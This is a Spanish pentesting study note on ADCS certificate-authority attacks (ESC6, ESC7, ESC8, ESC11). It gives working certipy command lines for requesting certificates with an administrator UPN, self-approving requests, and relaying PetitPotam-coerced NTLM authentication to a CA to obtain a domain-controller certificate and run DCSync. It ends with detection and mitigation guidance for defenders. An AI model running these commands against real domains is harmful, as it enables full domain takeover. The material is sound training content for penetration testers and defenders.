---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "ESC que atacan la CA, no la plantilla: SAN arbitrario CA-wide (ESC6), ACL de la CA (ESC7) y relay NTLM a la inscripción web (ESC8) o RPC (ESC11)"
Fecha de actualización: 2026-11-22
Nota previa: "[[39 - Escalada por plantillas (ESC1-ESC4)]]"
Nota siguiente: "[[41 - Mapeo débil y ESCs modernos (ESC9-ESC16)]]"
Area: "[[AD ADCS.base|ADCS]]"
---
---

Cuando ninguna plantilla es vulnerable, el fallo puede estar en la **propia CA**: su configuración global, su ACL o sus interfaces de red. Estos ESC no dependen de una plantilla concreta.

# ESC6 — SAN arbitrario a nivel de CA

Si la CA tiene activada la flag <mark style="background: #FFB86CA6;">`EDITF_ATTRIBUTESUBJECTALTNAME2`</mark>, **cualquier** solicitud puede especificar un SAN arbitrario — como ESC1, pero sobre **cualquier** plantilla de autenticación, aunque no permita elegir el sujeto. Lo detecta `certipy find` (campo `User Specified SAN: Enabled`). El abuso es un `req` con `-upn administrator` contra cualquier plantilla de cliente:

```shell-session
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'User' -upn administrator@inlanefreight.local -sid 'S-1-5-21-...-500'
```

> [!info]+ ESC6 y el parche de mayo de 2022
> El endurecimiento de `CVE-2022-26923` hizo que, en CAs parcheadas, el SAN del atributo **no** se use si el certificado lleva la extensión de SID fuerte. En la práctica ESC6 sigue vivo donde la flag está puesta y el entorno no aplica strong mapping, o combinado con ESC9/ESC16. Compruébalo, no lo descartes por viejo.

# ESC7 — ACL abusable sobre la CA

La CA tiene dos permisos sensibles: **ManageCA** (administrador de la CA) y **ManageCertificates** (gestor de certificados). Si los tienes (por una ACL mal puesta que `certipy find`/BloodHound marcan):

- <mark style="background: #FF5582A6;">**ManageCA** te deja activar tú mismo la flag `EDITF_ATTRIBUTESUBJECTALTNAME2`</mark> → crear un ESC6 y explotarlo.
- **ManageCA + ManageCertificates** te deja **aprobar solicitudes denegadas**: pides un cert ESC1 que la CA pone en "pendiente/denegado", y luego lo apruebas tú. Y ManageCA permite añadirte como *officer*.

```shell-session
# Añádete como officer (ManageCertificates) y habilita el SAN (ManageCA)
$ certipy ca -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -add-officer raj
$ certipy ca -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -enable-template 'SubCA'
# Pide (quedará pendiente) y luego apruébala tú mismo
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'SubCA' -upn administrator@inlanefreight.local  # -> request id N (failed)
$ certipy ca -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -issue-request N
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -retrieve N
```

# ESC8 — relay NTLM a la inscripción web

<mark style="background: #ADCCFFA6;">La interfaz de inscripción web de la CA (`http://<ca>/certsrv/`) acepta autenticación NTLM, y por defecto **no exige** protección de canal</mark>. Eso la hace relayable: coaccionas a una máquina de alto valor (el DC) para que se autentique contra ti, **relayas** esa autenticación a la web de la CA y obtienes un **certificado del DC** — que canjeas por un TGT y usas para DCSync. Es el patrón **coacción → relay → ADCS** de [[47 - Vulnerabilidades bleeding-edge]], aquí con todo el detalle del lado ADCS:

```mermaid
flowchart LR
    A[Atacante: certipy relay] -->|escucha| A
    A -->|Coerción: PetitPotam contra el DC| DC
    DC -->|Auth NTLM| A
    A -->|Relay a http://ca/certsrv| CA
    CA -->|Certificado de DC01$| A
    A -->|certipy auth -> TGT -> DCSync| DOM[Dominio]
```

```shell-session
# Terminal 1: relay a la CA pidiendo un cert de plantilla DomainController
$ certipy relay -target 'http://ca01.inlanefreight.local' -template DomainController
# Terminal 2: coacciona al DC a autenticarse contra el atacante
$ python3 PetitPotam.py <attacker-ip> 172.16.5.5
# Con el .pfx de DC01$ -> TGT -> DCSync
$ certipy auth -pfx dc01.pfx -dc-ip 172.16.5.5
```

<mark style="background: #8000E1A6;">ESC8 es, junto a la RBCD, el destino más rentable de la coerción en 2026</mark>: no necesita ninguna plantilla vulnerable, solo la web de la CA sin EPA (Extended Protection for Authentication).

# ESC11 — relay NTLM a la interfaz RPC

Variante de ESC8 contra la interfaz **RPC** de inscripción (`MS-ICPR`, `ICertPassage`): si la CA no exige `IF_ENFORCEENCRYPTICERTREQUEST`, su RPC también acepta NTLM relayado. Útil cuando la inscripción **web** no está, pero la CA sí:

```shell-session
$ certipy relay -target 'rpc://ca01.inlanefreight.local' -ca 'INLANEFREIGHT-CA' -template DomainController
```

> [!warning]+ Detección
> ESC8/ESC11 generan una **autenticación de máquina inesperada** (coerción) y la **emisión de un certificado** en la CA (`4886`/`4887`) a nombre del DC — altísima fidelidad. ESC7 deja cambios de configuración de la CA. Las mitigaciones para el informe: EPA + HTTPS en la web de la CA, firmar las solicitudes RPC, quitar `EDITF_ATTRIBUTESUBJECTALTNAME2`, auditar las ACL de la CA. Detección y OPSEC en [[42 - Persistencia por ADCS y detección]].
>
> Fuentes: [SpecterOps — Certified Pre-Owned](https://posts.specterops.io/certified-pre-owned-d95910965cd2), [Certipy wiki](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation), [ESC11 — Compass Security](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/). Coerción en [[47 - Vulnerabilidades bleeding-edge]].
